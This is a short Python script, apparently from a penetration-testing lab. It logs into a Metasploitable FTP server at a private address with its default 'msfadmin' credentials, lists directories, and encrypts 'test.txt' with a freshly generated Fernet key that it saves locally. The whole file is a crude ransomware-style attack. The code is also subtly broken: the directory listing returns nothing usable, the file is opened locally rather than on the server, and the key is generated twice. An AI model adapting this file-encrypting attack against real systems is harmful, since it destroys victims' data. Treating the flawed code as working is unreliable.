"""This program tried to access files via ftp and encrypt files accessed"""

import ftplib

from cryptography.fernet import Fernet

# connection details

hostname = "192.168.56.103"
username = "msfadmin"
password = "msfadmin"

# connect to server

ftp_server = ftplib.FTP(hostname, username, password)

# list directories

dir = ftp_server.dir()

# generate a key

key = Fernet.generate_key()
# create a cipher_suite

key = Fernet.generate_key()
# create a cipher_suite
cipher_suite = Fernet(key)

# and because the key is generated at random ,save the key
with open("key.txt", "w") as f:
    f.write(str(key.decode()))

# now open the file you want to encrypt
for files in dir:
    print(files)

    if files == "test.txt":
        with open(files, "r") as file:
            contents = file.read()
        with open(files, "w") as new_f:
            # encrypt the contents
            cont = contents.encode()
            encry = cipher_suite.encrypt(cont)
            new_f.write(encry.decode())
